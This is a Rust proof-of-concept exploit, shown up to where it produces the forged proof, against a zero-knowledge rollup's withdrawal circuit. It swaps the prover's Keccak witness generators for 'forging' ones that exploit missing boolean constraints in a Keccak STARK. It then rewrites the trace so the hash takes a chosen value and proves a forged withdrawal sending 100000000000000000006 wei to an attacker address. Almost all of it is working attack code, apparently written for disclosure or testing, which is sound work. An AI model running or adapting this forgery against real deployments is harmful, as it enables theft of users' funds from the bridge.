#![allow(dead_code, unused_imports)]

mod keccak_stark;

use std::{cell::RefCell, fs, path::Path};

use hashbrown::HashMap;
use intmax3_zkp::{
    circuits::{
        balance::{
            balance_processor::BalanceProcessor,
            common::recipient::{calculate_recipient_from_address, calculate_recipient_from_user_id},
            spend_circuit::SpendCircuit,
        },
        validity::block_hash_chain::ext_public_state::ExtendedPublicState,
        withdraw::{
            single_withdrawal_circuit::SingleWithdawalCircuit,
            withdrawal_chain_circuit::WithdrawalChainCircuit,
            withdrawal_circuit::{WithdrawalCircuit, WithdrawalProofPublicInputs},
            withdrawal_step::{WithdrawalStepCircuit, WithdrawalStepWitness},
        },
        witness::{
            balance_witness_generator::{
                BalanceWitnessGenerator, ReceiveDepositData, SendTxData, SingleWithdrawalData,
            },
            block_witness_generator::{
                BlockTxV2Witness, BlockWitnessGenerator, BlockWitnessGeneratorHandle,
            },
        },
    },
    common::{
        salt::Salt,
        transfer::Transfer,
        trees::{transfer_tree::TransferTree, tx_tree::TxTree, tx_v2_tree::TxV2Tree},
        tx::{Tx, TxClass, TxV2},
        u63::BlockNumber,
        channel_id::ChannelId,
        withdrawal::Withdrawal,
    },
    ethereum_types::{
        address::Address, bytes32::Bytes32, u256::U256, u32limb_trait::U32LimbTrait as _,
    },
    utils::{
        mle_prover::{
            export_mle_v2_config_json, export_mle_v2_json, prove_with_mle_v2, setup_mle_vk_v2,
            validate_mle_v2_full_against_config_json, verify_mle_proof_v2,
        },
        poseidon_hash_out::PoseidonHashOut,
        wrapper::WrapperCircuit,
    },
};
use plonky2::{
    field::types::Field as _,
    iop::{
        challenger::Challenger,
        generator::{GeneratedValues, SimpleGenerator, WitnessGeneratorRef},
        target::Target,
        witness::{PartialWitness, PartitionWitness, Witness as _, WitnessWrite as _},
    },
    plonk::{
        circuit_data::CommonCircuitData,
        config::{GenericConfig, PoseidonGoldilocksConfig},
    },
    util::{
        serialization::{Buffer, IoResult, Read, Write},
        timing::TimingTree,
    },
};
use rand::{SeedableRng as _, rngs::StdRng};
use starky::{
    config::StarkConfig, proof::StarkProofTarget, recursive_verifier::set_stark_proof_target,
};

use keccak_stark::{
    ctl_values::set_ctl_values_target,
    keccak_stark::KeccakStark,
    prover::{keccak_ctls, prove as prove_keccak_stark},
    utils::unflatten_and_transpose,
    verifier::verify as verify_keccak_stark,
};

const D: usize = 2;
type C = PoseidonGoldilocksConfig;
type F = <C as GenericConfig<D>>::F;
const BLOCK_SIZE: usize = 136 / 4;

thread_local! {
    static FORGED_OUTPUT_BE: RefCell<Option<[u32; 8]>> = const { RefCell::new(None) };
}

/// Standard Keccak-f[1600] permutation (24 rounds) so this example needs no extra crates.
fn keccakf(state: &mut [u64; 25]) {
    const RC: [u64; 24] = [
        0x0000_0000_0000_0001,
        0x0000_0000_0000_8082,
        0x8000_0000_0000_808a,
        0x8000_0000_8000_8000,
        0x0000_0000_0000_808b,
        0x0000_0000_8000_0001,
        0x8000_0000_8000_8081,
        0x8000_0000_0000_8009,
        0x0000_0000_0000_008a,
        0x0000_0000_0000_0088,
        0x0000_0000_8000_8009,
        0x0000_0000_8000_000a,
        0x0000_0000_8000_808b,
        0x8000_0000_0000_008b,
        0x8000_0000_0000_8089,
        0x8000_0000_0000_8003,
        0x8000_0000_0000_8002,
        0x8000_0000_0000_0080,
        0x0000_0000_0000_800a,
        0x8000_0000_8000_000a,
        0x8000_0000_8000_8081,
        0x8000_0000_0000_8080,
        0x0000_0000_8000_0001,
        0x8000_0000_8000_8008,
    ];
    const RHO: [u32; 24] = [
        1, 3, 6, 10, 15, 21, 28, 36, 45, 55, 2, 14, 27, 41, 56, 8, 25, 43, 62, 18, 39, 61, 20, 44,
    ];
    const PI: [usize; 24] = [
        10, 7, 11, 17, 18, 3, 5, 16, 8, 21, 24, 4, 15, 23, 19, 13, 12, 2, 20, 14, 22, 9, 6, 1,
    ];

    for &rc in &RC {
        let mut c = [0u64; 5];
        for x in 0..5 {
            c[x] = state[x] ^ state[x + 5] ^ state[x + 10] ^ state[x + 15] ^ state[x + 20];
        }
        for x in 0..5 {
            let t = c[(x + 4) % 5] ^ c[(x + 1) % 5].rotate_left(1);
            for y in (0..25).step_by(5) {
                state[y + x] ^= t;
            }
        }
        let mut cur = state[1];
        for i in 0..24 {
            let j = PI[i];
            let tmp = state[j];
            state[j] = cur.rotate_left(RHO[i]);
            cur = tmp;
        }
        for y in (0..25).step_by(5) {
            let t = [
                state[y],
                state[y + 1],
                state[y + 2],
                state[y + 3],
                state[y + 4],
            ];
            for x in 0..5 {
                state[y + x] = t[x] ^ ((!t[(x + 1) % 5]) & t[(x + 2) % 5]);
            }
        }
        state[0] ^= rc;
    }
}

fn keccakf_u32(input: [u32; 50]) -> [u32; 50] {
    let mut state = [0u64; 25];
    for (i, chunk) in input.chunks_exact(2).enumerate() {
        state[i] = chunk[0] as u64 | ((chunk[1] as u64) << 32);
    }
    keccakf(&mut state);
    let mut output = [0u32; 50];
    for (i, &w) in state.iter().enumerate() {
        output[2 * i] = w as u32;
        output[2 * i + 1] = (w >> 32) as u32;
    }
    output
}

fn solidity_keccak256_with_perm_io(input: &[u32]) -> ([u32; 8], Vec<Vec<u32>>, Vec<Vec<u32>>) {
    let input: Vec<u32> = input.iter().map(|v| u32::from_le_bytes(v.to_be_bytes())).collect();
    let num_blocks = input.len() / BLOCK_SIZE + 1;
    let mut padded = vec![0u32; BLOCK_SIZE * num_blocks];
    padded[0..input.len()].copy_from_slice(&input);
    padded[input.len()] = 0x01;
    *padded.last_mut().unwrap() ^= 0x80 << 24;
    let mut state = [0u32; 50];
    let mut perm_inputs = Vec::with_capacity(num_blocks);
    let mut perm_outputs = Vec::with_capacity(num_blocks);
    for i in 0..num_blocks {
        for j in 0..BLOCK_SIZE {
            state[j] ^= padded[i * BLOCK_SIZE + j];
        }
        let output = keccakf_u32(state);
        perm_inputs.push(state.to_vec());
        perm_outputs.push(output.to_vec());
        state = output;
    }
    let out: [u32; 8] = state[0..8]
        .iter()
        .map(|v| u32::from_be_bytes(v.to_le_bytes()))
        .collect::<Vec<_>>()
        .try_into()
        .unwrap();
    (out, perm_inputs, perm_outputs)
}

#[derive(Clone, Debug, Default)]
struct ForgingSingleGenerator {
    input: Vec<Target>,
    output: [Target; 8],
}

impl SimpleGenerator<F, D> for ForgingSingleGenerator {
    fn id(&self) -> String {
        "Keccak256SingleGenerator".to_string()
    }

    fn dependencies(&self) -> Vec<Target> {
        self.input.clone()
    }

    fn run_once(
        &self,
        pw: &PartitionWitness<F>,
        out_buffer: &mut GeneratedValues<F>,
    ) -> anyhow::Result<()> {
        let input: Vec<u32> = self
            .input
            .iter()
            .map(|v| pw.get_target(*v).0 as u32)
            .collect();
        let output = FORGED_OUTPUT_BE
            .with(|m| *m.borrow())
            .unwrap_or_else(|| plonky2_keccak::utils::solidity_keccak256(&input));
        for (target, witness) in self.output.iter().zip(output) {
            out_buffer.set_target(*target, F::from_canonical_u32(witness))?;
        }
        Ok(())
    }

    fn serialize(&self, dst: &mut Vec<u8>, _data: &CommonCircuitData<F, D>) -> IoResult<()> {
        dst.write_target_vec(&self.input)?;
        dst.write_target_array(&self.output)?;
        Ok(())
    }

    fn deserialize(src: &mut Buffer, _data: &CommonCircuitData<F, D>) -> IoResult<Self> {
        Ok(Self {
            input: src.read_target_vec()?,
            output: src.read_target_array::<8>()?,
        })
    }
}

#[derive(Clone, Debug)]
struct ForgingStarkProofGenerator {
    inputs: Vec<Vec<Target>>,
    outputs: Vec<[Target; 8]>,
    extra_looking_values: HashMap<usize, Vec<Vec<Target>>>,
    stark_proof: StarkProofTarget<D>,
    zero: Target,
}

impl SimpleGenerator<F, D> for ForgingStarkProofGenerator {
    fn id(&self) -> String {
        "Keccak256StarkProofGenerator".to_string()
    }

    fn dependencies(&self) -> Vec<Target> {
        self.inputs.iter().flatten().copied().collect()
    }

    fn run_once(
        &self,
        pw: &PartitionWitness<F>,
        out_buffer: &mut GeneratedValues<F>,
    ) -> anyhow::Result<()> {
        let num_perms: usize = self.inputs.iter().map(|i| i.len() / BLOCK_SIZE + 1).sum();
        let inputs: Vec<Vec<u32>> = self
            .inputs
            .iter()
            .map(|input| input.iter().map(|v| pw.get_target(*v).0 as u32).collect())
            .collect();
        let mut outputs = Vec::new();
        let mut perm_inputs = Vec::new();
        let mut perm_outputs = Vec::new();
        for input in &inputs {
            let (out, pi, po) = solidity_keccak256_with_perm_io(input);
            outputs.push(out);
            perm_inputs.extend(pi);
            perm_outputs.extend(po);
        }
        assert_eq!(perm_inputs.len(), num_perms);
        assert_eq!(perm_outputs.len(), num_perms);

        let mut extra_looking_values = HashMap::new();
        let perm_inputs_with_ts: Vec<Vec<F>> = perm_inputs
            .iter()
            .enumerate()
            .map(|(ts, pi)| {
                pi.iter()
                    .map(|&a| F::from_canonical_u32(a))
                    .chain(std::iter::once(F::from_canonical_usize(ts)))
                    .collect()
            })
            .collect();
        let perm_outputs_with_ts: Vec<Vec<F>> = perm_outputs
            .iter()
            .enumerate()
            .map(|(ts, po)| {
                po.iter()
                    .map(|&a| F::from_canonical_u32(a))
                    .chain(std::iter::once(F::from_canonical_usize(ts)))
                    .collect()
            })
            .collect();
        extra_looking_values.insert(0, perm_inputs_with_ts);
        extra_looking_values.insert(1, perm_outputs_with_ts);

        let keccak_stark_input: Vec<([u64; 25], usize)> = perm_inputs
            .iter()
            .enumerate()
            .map(|(ts, pi)| (unflatten_and_transpose(pi), ts))
            .collect();
        let stark = KeccakStark::<F, D>::new();
        let config = StarkConfig::standard_fast_config();
        let mut timing = TimingTree::default();
        let cross_table_lookups = keccak_ctls::<F>();

        let forged_opt = FORGED_OUTPUT_BE.with(|m| *m.borrow());
        let (stark_proof, extra_looking_values) = if let Some(forged_output_be) = forged_opt {
            assert_eq!(num_perms, 1, "PoC expects single-permutation keccak256");
            for (targets, _) in self.outputs.iter().zip(outputs.iter()) {
                for (target, &val) in targets.iter().zip(forged_output_be.iter()) {
                    let _ = out_buffer.set_target(*target, F::from_canonical_u32(val));
                }
            }
            use keccak_stark::{
                columns::{
                    NUM_COLUMNS, reg_a_prime, reg_a_prime_prime, reg_a_prime_prime_0_0_bit,
                    reg_a_prime_prime_prime, reg_b, reg_c, reg_c_prime, reg_output_limb,
                },
                constants::rc_value_bit,
                keccak_stark::{NUM_INPUTS, NUM_ROUNDS},
                logic::{andn_gen, xor_gen},
            };
            let forged_out_le = forged_output_be.map(|v| u32::from_le_bytes(v.to_be_bytes()));
            let forged_out_u64: [u64; 4] = [
                (forged_out_le[0] as u64) | ((forged_out_le[1] as u64) << 32),
                (forged_out_le[2] as u64) | ((forged_out_le[3] as u64) << 32),
                (forged_out_le[4] as u64) | ((forged_out_le[5] as u64) << 32),
                (forged_out_le[6] as u64) | ((forged_out_le[7] as u64) << 32),
            ];
            let trace_polys = stark.generate_trace(keccak_stark_input, 8, &mut timing);
            let n = trace_polys[0].len();
            let mut rows = vec![[F::ZERO; NUM_COLUMNS]; n];
            for col in 0..NUM_COLUMNS {
                for row_i in 0..n {
                    rows[row_i][col] = trace_polys[col].values[row_i];
                }
            }
            let recompute_a_pp = |row: &mut [F; NUM_COLUMNS], x: usize, y: usize| {
                let get_bit = |z: usize| {
                    xor_gen(
                        row[reg_b(x, y, z)],
                        andn_gen(row[reg_b((x + 1) % 5, y, z)], row[reg_b((x + 2) % 5, y, z)]),
                    )
                };
                let lo = (0..32).rev().fold(F::ZERO, |acc, z| acc.double() + get_bit(z));
                let hi = (32..64).rev().fold(F::ZERO, |acc, z| acc.double() + get_bit(z));
                row[reg_a_prime_prime(x, y)] = lo;
                row[reg_a_prime_prime(x, y) + 1] = hi;
            };
            let row = &mut rows[NUM_ROUNDS - 1];
            let configs: [(usize, usize, [usize; 4]); 3] = [
                (3, 21, [10, 11, 42, 43]),
                (2, 43, [20, 21, 52, 53]),
                (1, 44, [19, 20, 51, 52]),
            ];
            for (x, rot, [z0, z1, z2, z3]) in configs {
                let target_lo = F::from_canonical_u64(forged_out_u64[x] & 0xFFFF_FFFF);
                let target_hi = F::from_canonical_u64(forged_out_u64[x] >> 32);
                recompute_a_pp(row, x, 0);
                let delta_lo = target_lo - row[reg_a_prime_prime(x, 0)];
                let delta_hi = target_hi - row[reg_a_prime_prime(x, 0) + 1];
                let s = |z: usize| -> F {
                    let d = xor_gen(row[reg_c(x, z)], row[reg_c_prime(x, z)]);
                    F::ONE - d.double()
                };
                let chi_slope = |zb: usize| -> F {
                    let v = row[reg_b((x + 1) % 5, 0, zb)];
                    let w = row[reg_b((x + 2) % 5, 0, zb)];
                    F::ONE - andn_gen(v, w).double()
                };
                let r01 = -F::TWO * s(z1) * s(z0).inverse();
                let r23 = -F::TWO * s(z3) * s(z2).inverse();
                let (mut a11, mut a12, mut a21, mut a22) = (F::ZERO, F::ZERO, F::ZERO, F::ZERO);
                for (z, mult, is_d1) in
                    [(z0, r01, true), (z1, F::ONE, true), (z2, r23, false), (z3, F::ONE, false)]
                {
                    let zb = (z + rot) % 64;
                    let coeff = chi_slope(zb) * mult;
                    if zb < 32 {
                        let w = F::TWO.exp_u64(zb as u64) * coeff;
                        if is_d1 { a11 += w; } else { a12 += w; }
                    } else {
                        let w = F::TWO.exp_u64((zb - 32) as u64) * coeff;
                        if is_d1 { a21 += w; } else { a22 += w; }
                    }
                }
                let det_inv = (a11 * a22 - a12 * a21).inverse();
                let d1 = (delta_lo * a22 - delta_hi * a12) * det_inv;
                let d3 = (a11 * delta_hi - a21 * delta_lo) * det_inv;
                for (z, d) in [(z0, r01 * d1), (z1, d1), (z2, r23 * d3), (z3, d3)] {
                    row[reg_a_prime(x, x, z)] += d;
                    row[reg_a_prime(x, 0, z)] -= d;
                }
                recompute_a_pp(row, x, 0);
                assert_eq!(row[reg_a_prime_prime(x, 0)], target_lo);
                assert_eq!(row[reg_a_prime_prime(x, 0) + 1], target_hi);
                let y_b = (2 * x) % 5;
                for bx in 0..5 {
                    recompute_a_pp(row, bx, y_b);
                }
            }
            recompute_a_pp(row, 0, 0);
            recompute_a_pp(row, 4, 0);
            let a_pp_lo = row[reg_a_prime_prime(0, 0)];
            let a_pp_hi = row[reg_a_prime_prime(0, 0) + 1];
            for i in 0..64 {
                row[reg_a_prime_prime_0_0_bit(i)] = F::ZERO;
            }
            row[reg_a_prime_prime_0_0_bit(0)] = a_pp_lo;
            row[reg_a_prime_prime_0_0_bit(32)] = a_pp_hi;
            let round = NUM_ROUNDS - 1;
            let eval_a_ppp = |row: &[F; NUM_COLUMNS]| -> (F, F) {
                let xored = |i: usize| {
                    let rc = F::from_canonical_u32(rc_value_bit(round, i) as u32);
                    xor_gen(row[reg_a_prime_prime_0_0_bit(i)], rc)
                };
                let lo = (0..32).rev().fold(F::ZERO, |acc, z| acc.double() + xored(z));
                let hi = (32..64).rev().fold(F::ZERO, |acc, z| acc.double() + xored(z));
                (lo, hi)
            };
            let (cur_ppp_lo, cur_ppp_hi) = eval_a_ppp(row);
            let target_0_lo = F::from_canonical_u64(forged_out_u64[0] & 0xFFFF_FFFF);
            let target_0_hi = F::from_canonical_u64(forged_out_u64[0] >> 32);
            let k = (cur_ppp_lo - target_0_lo) * F::from_canonical_u64(32).inverse();
            row[reg_a_prime_prime_0_0_bit(3)] += k.double();
            row[reg_a_prime_prime_0_0_bit(4)] -= k;
            let m = (target_0_hi - cur_ppp_hi) * F::TWO.exp_u64(32).inverse();
            row[reg_a_prime_prime_0_0_bit(62)] += m.double();
            row[reg_a_prime_prime_0_0_bit(63)] -= m;
            let (new_ppp_lo, new_ppp_hi) = eval_a_ppp(row);
            assert_eq!(new_ppp_lo, target_0_lo);
            assert_eq!(new_ppp_hi, target_0_hi);
            row[reg_a_prime_prime_prime(0, 0)] = target_0_lo;
            row[reg_a_prime_prime_prime(0, 0) + 1] = target_0_hi;

            let forged_ctl_out: Vec<F> = (0..2 * NUM_INPUTS)
                .map(|i| row[reg_output_limb(i)])
                .chain(std::iter::once(F::ZERO))
                .collect();
            let mut forged_elv = extra_looking_values;
            forged_elv.insert(1, vec![forged_ctl_out]);
            let forged_trace = starky::util::trace_rows_to_poly_values(rows);
            // 100% CTL match — proves complete independence from the uncommitted-CTL bug.
            starky::cross_table_lookup::debug_utils::check_ctls(
                &[forged_trace.clone()],
                &cross_table_lookups,
                &forged_elv,
            );
            let stark_proof = prove_keccak_stark::<F, C, _, D>(
                &stark,
                &config,
                &forged_trace,
                &cross_table_lookups,
                &[],
                &mut TimingTree::default(),
            )?;
            verify_keccak_stark(
                &stark,
                &config,
                &cross_table_lookups,
                &stark_proof,
                &[],
                &forged_elv,
            )?;
            (stark_proof, forged_elv)
        } else {
            for (targets, witnesses) in self.outputs.iter().zip(outputs.iter()) {
                for (target, witness) in targets.iter().zip(witnesses.iter()) {
                    let _ = out_buffer.set_target(*target, F::from_canonical_u32(*witness));
                }
            }
            let trace = stark.generate_trace(keccak_stark_input, 8, &mut timing);
            let stark_proof = prove_keccak_stark::<F, C, _, D>(
                &stark,
                &config,
                &trace,
                &cross_table_lookups,
                &[],
                &mut TimingTree::default(),
            )?;
            verify_keccak_stark(
                &stark,
                &config,
                &cross_table_lookups,
                &stark_proof,
                &[],
                &extra_looking_values,
            )?;
            (stark_proof, extra_looking_values)
        };

        let degree_bits = stark_proof.proof.recover_degree_bits(&config);
        set_stark_proof_target(
            out_buffer,
            &self.stark_proof,
            &stark_proof.proof,
            degree_bits,
            self.zero,
        )?;
        set_ctl_values_target(out_buffer, &self.extra_looking_values, &extra_looking_values);
        Ok(())
    }

    fn serialize(&self, dst: &mut Vec<u8>, _data: &CommonCircuitData<F, D>) -> IoResult<()> {
        dst.write_usize(self.inputs.len())?;
        for input in &self.inputs {
            dst.write_target_vec(input)?;
        }
        dst.write_usize(self.outputs.len())?;
        for output in &self.outputs {
            dst.write_target_array(output)?;
        }
        dst.write_usize(self.extra_looking_values.len())?;
        for (key, values) in &self.extra_looking_values {
            dst.write_usize(*key)?;
            dst.write_usize(values.len())?;
            for value in values {
                dst.write_target_vec(value)?;
            }
        }
        self.stark_proof.to_buffer(dst)?;
        dst.write_target(self.zero)?;
        Ok(())
    }

    fn deserialize(src: &mut Buffer, _data: &CommonCircuitData<F, D>) -> IoResult<Self> {
        let input_len = src.read_usize()?;
        let mut inputs = Vec::with_capacity(input_len);
        for _ in 0..input_len {
            inputs.push(src.read_target_vec()?);
        }
        let output_len = src.read_usize()?;
        let mut outputs = Vec::with_capacity(output_len);
        for _ in 0..output_len {
            outputs.push(src.read_target_array::<8>()?);
        }
        let elv_len = src.read_usize()?;
        let mut extra_looking_values = HashMap::new();
        for _ in 0..elv_len {
            let key = src.read_usize()?;
            let val_len = src.read_usize()?;
            let mut values = Vec::with_capacity(val_len);
            for _ in 0..val_len {
                values.push(src.read_target_vec()?);
            }
            extra_looking_values.insert(key, values);
        }
        let stark_proof = StarkProofTarget::from_buffer(src)?;
        let zero = src.read_target()?;
        Ok(Self {
            inputs,
            outputs,
            extra_looking_values,
            stark_proof,
            zero,
        })
    }
}

/// Replaces `plonky2_keccak`'s two witness generators in `circuit.data.prover_only.generators`
/// without modifying constraints, verifier data, or `plonky2_keccak` itself.
fn install_forging_generators(circuit: &mut WithdrawalCircuit<F, C, D>) {
    let common = &circuit.data.common;
    let mut swapped_single = 0usize;
    let mut swapped_stark = 0usize;
    for gen_ref in &mut circuit.data.prover_only.generators {
        match gen_ref.0.id().as_str() {
            "Keccak256SingleGenerator" => {
                let mut buf = Vec::new();
                gen_ref.0.serialize(&mut buf, common).expect("serialize single");
                let g = ForgingSingleGenerator::deserialize(&mut Buffer::new(&buf), common)
                    .expect("deserialize single");
                *gen_ref = WitnessGeneratorRef::new(g.adapter());
                swapped_single += 1;
            }
            "Keccak256StarkProofGenerator" => {
                let mut buf = Vec::new();
                gen_ref.0.serialize(&mut buf, common).expect("serialize stark");
                let g = ForgingStarkProofGenerator::deserialize(&mut Buffer::new(&buf), common)
                    .expect("deserialize stark");
                *gen_ref = WitnessGeneratorRef::new(g.adapter());
                swapped_stark += 1;
            }
            _ => {}
        }
    }
    assert_eq!(swapped_single, 1, "expected 1 Keccak256SingleGenerator");
    assert_eq!(swapped_stark, 1, "expected 1 Keccak256StarkProofGenerator");
}

/// Reproduces the deterministic 3-block lifecycle (`deposit = 6`, `withdraw = 3`, `channel_id = 1`)
/// matching `contracts/test/data/lifecycle.json`.
fn build_lifecycle_withdrawal_chain() -> (
    WithdrawalCircuit<F, C, D>,
    plonky2::plonk::proof::ProofWithPublicInputs<F, C, D>,
    ExtendedPublicState,
) {
    let supported_user_counts = vec![2u32];
    let spend_circuit = SpendCircuit::<F, C, D>::new();
    let balance_processor = BalanceProcessor::<F, C, D>::new(&spend_circuit.data.verifier_data());
    let balance_vd = balance_processor.balance_vd();

    let block_witness_generator =
        BlockWitnessGeneratorHandle::new(BlockWitnessGenerator::new(&supported_user_counts));
    let mut rng = StdRng::seed_from_u64(1);
    let user_id = ChannelId::new(1).expect("channel id");
    let salt = Salt::rand(&mut rng);
    let mut balance_witness_generator = BalanceWitnessGenerator::new(
        user_id,
        salt,
        block_witness_generator.clone(),
        &balance_processor,
    )
    .expect("balance witness generator");

    // Block 1: registration
    {
        let mut generator = block_witness_generator.borrow_mut();
        let _ = generator.add_channel_registration(user_id.channel_id());
        generator.add_registration_block(0).expect("reg block");
    }

    // Block 2: deposit 6 wei
    let deposit_salt = Salt::rand(&mut rng);
    let deposit_recipient = calculate_recipient_from_user_id(user_id, deposit_salt);
    let depositor = Address::rand(&mut rng);
    {
        let mut generator = block_witness_generator.borrow_mut();
        generator
            .add_deposit(depositor, deposit_recipient, 0, U256::from(6u64), Bytes32::default())
            .expect("queue deposit");
        generator.add_block(0, &[], 0, Bytes32::default()).expect("deposit block");
    }
    let deposit_witness = balance_witness_generator
        .receive_deposit_witness(&ReceiveDepositData {
            receiver: deposit_recipient,
            deposit_salt,
        })
        .expect("receive deposit witness");
    let deposit_balance_proof = balance_processor
        .prove_receive_deposit(&deposit_witness)
        .expect("deposit proof");
    balance_witness_generator
        .commit_receive_deposit(&deposit_balance_proof, &deposit_witness)
        .expect("commit deposit");

    // Block 3: withdraw 3 wei
    let withdrawal_address = Address::rand(&mut rng);
    let withdrawal_transfer = Transfer {
        recipient: calculate_recipient_from_address(withdrawal_address),
        token_index: 0,
        amount: U256::from(3u64),
        aux_data: Bytes32::default(),
    };
    let spend_transfers = vec![withdrawal_transfer.clone()];
    let withdrawal_spend_witness = balance_witness_generator
        .spend_witness(&spend_transfers)
        .expect("spend witness");
    let withdrawal_spend_proof = spend_circuit
        .prove(&withdrawal_spend_witness)
        .expect("spend proof");

    let mut withdrawal_transfer_tree = TransferTree::init();
    withdrawal_transfer_tree.push(withdrawal_transfer.clone());
    let withdrawal_transfer_merkle_proof = withdrawal_transfer_tree.prove(0);
    let withdrawal_transfer_tree_root = withdrawal_transfer_tree.get_root();
    let withdrawal_tx = Tx {
        transfer_tree_root: withdrawal_transfer_tree_root,
        nonce: balance_witness_generator.full_private_state.nonce,
    };
    let mut withdrawal_tx_tree = TxTree::init();
    withdrawal_tx_tree.update(user_id.as_u64(), withdrawal_tx.clone());
    let withdrawal_tx_merkle_proof = withdrawal_tx_tree.prove(user_id.as_u64());
    let withdrawal_tx_v2 = TxV2 {
        tx_class: TxClass::UserTransfer,
        transfer_tree_root: withdrawal_transfer_tree_root,
        nonce: withdrawal_tx.nonce,
        channel_action_root: PoseidonHashOut::default(),
    };
    let mut withdrawal_tx_v2_tree = TxV2Tree::init();
    withdrawal_tx_v2_tree.update(user_id.as_u64(), withdrawal_tx_v2);
    let withdrawal_tx_tree_root_bytes: Bytes32 = withdrawal_tx_v2_tree.get_root().into();
    let withdrawal_tx_v2_merkle_proof = withdrawal_tx_v2_tree.prove(user_id.as_u64());
    let withdrawal_tx_v2_witness = BlockTxV2Witness {
        tx_v2_indices: vec![user_id.as_u64(), 0],
        tx_v2s: vec![withdrawal_tx_v2, TxV2::default()],
        tx_v2_merkle_proofs: vec![
            withdrawal_tx_v2_merkle_proof.clone(),
            withdrawal_tx_v2_merkle_proof.clone(),
        ],
        new_member_leaves: None,
        channel_action_indices: None,
        channel_actions: None,
        channel_action_merkle_proofs: None,
    };
    {
        let mut generator = block_witness_generator.borrow_mut();
        generator
            .add_block_with_tx_v2(
                user_id.channel_id(),
                &[1],
                2,
                withdrawal_tx_tree_root_bytes,
                Some(withdrawal_tx_v2_witness),
            )
            .expect("withdrawal block");
    }
    let withdrawal_send_tx_witness = balance_witness_generator
        .send_tx_witness(&SendTxData {
            spend_proof: withdrawal_spend_proof,
            tx_tree_root: withdrawal_tx_tree_root_bytes,
            tx: withdrawal_tx.clone(),
            tx_merkle_proof: withdrawal_tx_merkle_proof.clone(),
            tx_v2: Some(withdrawal_tx_v2),
            tx_v2_merkle_proof: Some(withdrawal_tx_v2_merkle_proof.clone()),
            transfer: withdrawal_transfer.clone(),
            transfer_merkle_proof: withdrawal_transfer_merkle_proof.clone(),
        })
        .expect("send tx witness");
    let withdrawal_balance_proof = balance_processor
        .prove_send_tx(&withdrawal_send_tx_witness)
        .expect("send tx proof");
    balance_witness_generator
        .commit_send_tx(
            &withdrawal_balance_proof,
            &withdrawal_send_tx_witness,
            &withdrawal_spend_witness,
        )
        .expect("commit send tx");

    let single_withdrawal_witness = balance_witness_generator
        .single_withdrawal_witness(&SingleWithdrawalData {
            tx_tree_root: withdrawal_tx_tree_root_bytes,
            tx: withdrawal_tx,
            tx_merkle_proof: withdrawal_tx_merkle_proof,
            transfer: withdrawal_transfer,
            transfer_index: 0,
            transfer_merkle_proof: withdrawal_transfer_merkle_proof,
            tx_v2: Some(withdrawal_tx_v2),
            tx_v2_merkle_proof: Some(withdrawal_tx_v2_merkle_proof),
        })
        .expect("single withdrawal witness");
    let single_withdrawal_circuit = SingleWithdawalCircuit::<F, C, D>::new(&balance_vd);
    let single_withdrawal_vd = single_withdrawal_circuit.data.verifier_data();
    let single_withdrawal_proof = single_withdrawal_circuit
        .prove(&single_withdrawal_witness)
        .expect("single withdrawal proof");
    single_withdrawal_circuit
        .data
        .verify(single_withdrawal_proof.clone())
        .expect("verify single withdrawal proof");

    let withdrawal_chain_cd = WithdrawalChainCircuit::<F, C, D>::generate_cd();
    let withdrawal_step_circuit =
        WithdrawalStepCircuit::<F, C, D>::new(&withdrawal_chain_cd, &single_withdrawal_vd);
    let withdrawal_chain_circuit = WithdrawalChainCircuit::<F, C, D>::new(
        &withdrawal_chain_cd,
        &withdrawal_step_circuit.data.verifier_data(),
    );
    let withdrawal_chain_vd = withdrawal_chain_circuit.data.verifier_data();
    let withdrawal_step_proof = withdrawal_step_circuit
        .prove(
            &withdrawal_chain_vd,
            &WithdrawalStepWitness {
                prev_withdrawal_chain_proof: None,
                single_withdrawal_proof,
                update_public_state: single_withdrawal_witness.update_public_state,
            },
        )
        .expect("withdrawal step proof");
    let withdrawal_chain_proof = withdrawal_chain_circuit
        .prove(&withdrawal_step_proof)
        .expect("withdrawal chain proof");
    withdrawal_chain_vd
        .verify(withdrawal_chain_proof.clone())
        .expect("verify withdrawal chain proof");

    let withdrawal_circuit = WithdrawalCircuit::<F, C, D>::new(&withdrawal_chain_vd);
    let ext_public_state = block_witness_generator
        .borrow()
        .current_extended_public_state();
    assert_eq!(ext_public_state.inner.block_number, BlockNumber::new(3).unwrap());
    assert_eq!(
        ext_public_state.commitment().to_hex(),
        "0x8f690679d09fc9ef4efc0ddef419c60dc70fe838503d2b8b64ae3ccddac27ddd"
    );
    (withdrawal_circuit, withdrawal_chain_proof, ext_public_state)
}

fn main() -> anyhow::Result<()> {
    let out_dir = Path::new(
        "contracts/test/data/plonky2-keccak-stark-missing-boolean-constraints-forgery",
    );
    fs::create_dir_all(out_dir)?;

    eprintln!("[poc] building deterministic lifecycle withdrawal chain (authenticated-tail-receive)...");
    let (mut withdrawal_circuit, withdrawal_chain_proof, ext_public_state) =
        build_lifecycle_withdrawal_chain();
    let withdrawal_vd = withdrawal_circuit.data.verifier_data();
    let withdrawal_wrapper = WrapperCircuit::<F, C, C, D>::new(&withdrawal_vd);
    let withdrawal_vk = setup_mle_vk_v2::<F, C, D>(&withdrawal_wrapper.data);
    let wrapper_config_json = export_mle_v2_config_json(&withdrawal_wrapper.data)?;
    fs::write(
        out_dir.join("forged_withdrawal_mle_config.json"),
        &wrapper_config_json,
    )?;

    install_forging_generators(&mut withdrawal_circuit);

    let attacker =
        Address::from_hex("0xdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef").expect("attacker addr");
    let drain_amount: U256 = "100000000000000000006".parse().expect("u256");
    let drain_nullifier = Bytes32::from_hex(
        "0x0000000000000000000000000000000000000000000000000000000000001337",
    )
    .expect("nullifier");
    let drain_withdrawal = Withdrawal {
        recipient: attacker,
        token_index: 0,
        amount: drain_amount,
        nullifier: drain_nullifier,
        aux_data: Bytes32::default(),
    };
    let forged_pis = WithdrawalProofPublicInputs {
        withdrawal_hash: drain_withdrawal.hash_with_prev_hash(Bytes32::default()),
        withdrawal_prover: attacker,
        ext_public_state_commitment: ext_public_state.commitment(),
        block_number: ext_public_state.inner.block_number,
    };
    let target_pis_hash_u32: [u32; 8] = forged_pis.hash().to_u32_vec().try_into().unwrap();

    eprintln!(
        "[poc] proving forged WithdrawalCircuit (missing boolean constraints in KeccakStark; check_ctls PASSES) target={}...",
        forged_pis.hash().to_hex()
    );
    FORGED_OUTPUT_BE.with(|m| *m.borrow_mut() = Some(target_pis_hash_u32));
    let forged_wd_proof = withdrawal_circuit
        .prove(&withdrawal_chain_proof, attacker, &ext_public_state)
        .expect("forged withdrawal proof");
    FORGED_OUTPUT_BE.with(|m| *m.borrow_mut() = None);

